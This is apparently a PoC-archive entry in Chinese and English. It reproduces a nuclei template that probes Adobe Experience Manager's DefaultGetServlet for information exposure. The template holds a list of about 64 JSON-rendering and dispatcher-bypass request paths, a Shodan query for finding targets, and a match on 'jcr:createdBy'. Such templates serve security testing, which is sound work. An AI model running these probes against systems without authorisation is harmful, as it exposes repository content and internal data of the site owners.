---
title: 'aem-default-get-servlet: AEM DefaultGetServlet'
cve: ''
severity: 低危
type: ''
vendor: adobe
product: aem-default-get-servlet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-default-get-servlet.yaml
biupoc_url: https://poc.biu.life/ti/KyN2GJfQO55bEPU3_7n4CkgYSk_sDdPEJ8mD6ieeNZwiBCo7V5dRAqTt9N1RTfsAHCjAt2cmrks6JlocwQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-default-get-servlet.yaml
- https://stackoverflow.com/questions/77324816/aem-defaultgetservlet-is-getting-called-when-i-set-my-servlet-to-a-slingallmetho
- https://sling.apache.org/documentation/bundles/rendering-content-default-get-servlets.html
- https://experienceleaguecommunities.adobe.com/t5/experience-manager-guides/defaultgetservlet-leads-to-access-of-aem-nodes/td-p/540335
- https://github.com/apache/sling-org-apache-sling-servlets-get/blob/master/src/main/java/org/apache/sling/servlets/get/impl/DefaultGetServlet.java
- https://github.com/vulnerabilitylabs/aem-hacker
- https://s4e.io/tools/aem-defaultgetservlet-scanner
- https://www.aemstuff.com/osgi/aem56.html
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/security/security-checklist
- https://adapt.to/2019/presentations/adaptto2019-securing-aem-webapps-by-hacking-them-mikhail-egorov.pdf
---

# aem-default-get-servlet: AEM DefaultGetServlet

> 数据来源：[BiuPoC](https://poc.biu.life/ti/KyN2GJfQO55bEPU3_7n4CkgYSk_sDdPEJ8mD6ieeNZwiBCo7V5dRAqTt9N1RTfsAHCjAt2cmrks6JlocwQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：aem-default-get-servlet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Sensitive information might be exposed via AEM DefaultGetServlet.

## PoC

```yaml
id: aem-default-get-servlet

info:
  name: AEM DefaultGetServlet
  author: DhiyaneshDk
  severity: low
  description: Sensitive information might be exposed via AEM DefaultGetServlet.
  reference:
    - https://speakerdeck.com/0ang3el/hunting-for-security-bugs-in-aem-webapps?slide=43
    - https://github.com/thomashartm/burp-aem-scanner/blob/master/src/main/java/burp/actions/dispatcher/GetServletExposed.java
  classification:
    cpe: cpe:2.3:a:adobe:experience_manager:*:*:*:*:*:*:*:*
  metadata:
    max-request: 64
    vendor: adobe
    product: experience_manager
    shodan-query: http.component:"Adobe Experience Manager"
  tags: aem,adobe,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}{{paths}}"

    payloads:
      paths:
        - "/etc"
        - "/var"
        - "/apps"
        - "/home"
        - "///etc"
        - "///var"
        - "///apps"
        - "///home"
        - "/.json"
        - "/.1.json"
        - "/....4.2.1....json"
        - "/.json?FNZ.css"
        - "/.json?FNZ.ico"
        - "/.json?FNZ.html"
        - "/.json/FNZ.css"
        - "/.json/FNZ.html"
        - "/.json/FNZ.png"
        - "/.json/FNZ.ico"
        - "/.children.1.json"
        - "/.children....4.2.1....json"
        - "/.children.json?FNZ.css"
        - "/.children.json?FNZ.ico"
        - "/.children.json?FNZ.html"
        - "/.children.json/FNZ.css"
        - "/.children.json/FNZ.html"
        - "/.children.json/FNZ.png"
        - "/.children.json/FNZ.ico"
        - "/etc.json"
        - "/etc.1.json"
        - "/etc....4.2.1....json"
        - "/etc.json?FNZ.css"
        - "/etc.json?FNZ.ico"
        - "/etc.json?FNZ.html"
        - "/etc.json/FNZ.css"
        - "/etc.json/FNZ.html"
        - "/etc.json/FNZ.ico"
        - "/etc.children.json"
        - "/etc.children.1.json"
        - "/etc.children....4.2.1....json"
        - "/etc.children.json?FNZ.css"
        - "/etc.children.json?FNZ.ico"
        - "/etc.children.json?FNZ.html"
        - "/etc.children.json/FNZ.css"
        - "/etc.children.json/FNZ.html"
        - "/etc.children.json/FNZ.png"
        - "/etc.children.json/FNZ.ico"
        - "///etc.json"
        - "///etc.1.json"
        - "///etc....4.2.1....json"
        - "///etc.json?FNZ.css"
        - "///etc.json?FNZ.ico"
        - "///etc.json/FNZ.html"
        - "///etc.json/FNZ.png"
        - "///etc.json/FNZ.ico"
        - "///etc.children.json"
        - "///etc.children.1.json"
        - "///etc.children....4.2.1....json"
        - "///etc.children.json?FNZ.css"
        - "///etc.children.json?FNZ.ico"
        - "///etc.children.json?FNZ.html"
        - "///etc.children.json/FNZ.css"
        - "///etc.children.json/FNZ.html"
        - "///etc.children.json/FNZ.png"
        - "///etc.children.json/FNZ.ico"
    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - 'jcr:createdBy'
        condition: and
# digest: 4a0a00473045022100e5273e0c26aea46b61c2c741da70ae92bd5929568ba31d12eb9719325f91bf6202203f00a53dd09bee8eb3403cf692f7a88c22abd94113a4dda6e65a4d9ebdd21969:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aem-default-get-servlet-aem-defaultgetservlet.yaml`](../../pocs/2025/2025_aem-default-get-servlet-aem-defaultgetservlet.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/aem/aem-default-get-servlet.yaml
- https://stackoverflow.com/questions/77324816/aem-defaultgetservlet-is-getting-called-when-i-set-my-servlet-to-a-slingallmetho
- https://sling.apache.org/documentation/bundles/rendering-content-default-get-servlets.html
- https://experienceleaguecommunities.adobe.com/t5/experience-manager-guides/defaultgetservlet-leads-to-access-of-aem-nodes/td-p/540335
- https://github.com/apache/sling-org-apache-sling-servlets-get/blob/master/src/main/java/org/apache/sling/servlets/get/impl/DefaultGetServlet.java
- https://github.com/vulnerabilitylabs/aem-hacker
- https://s4e.io/tools/aem-defaultgetservlet-scanner
- https://www.aemstuff.com/osgi/aem56.html
- https://experienceleague.adobe.com/en/docs/experience-manager-65/content/security/security-checklist
- https://adapt.to/2019/presentations/adaptto2019-securing-aem-webapps-by-hacking-them-mikhail-egorov.pdf
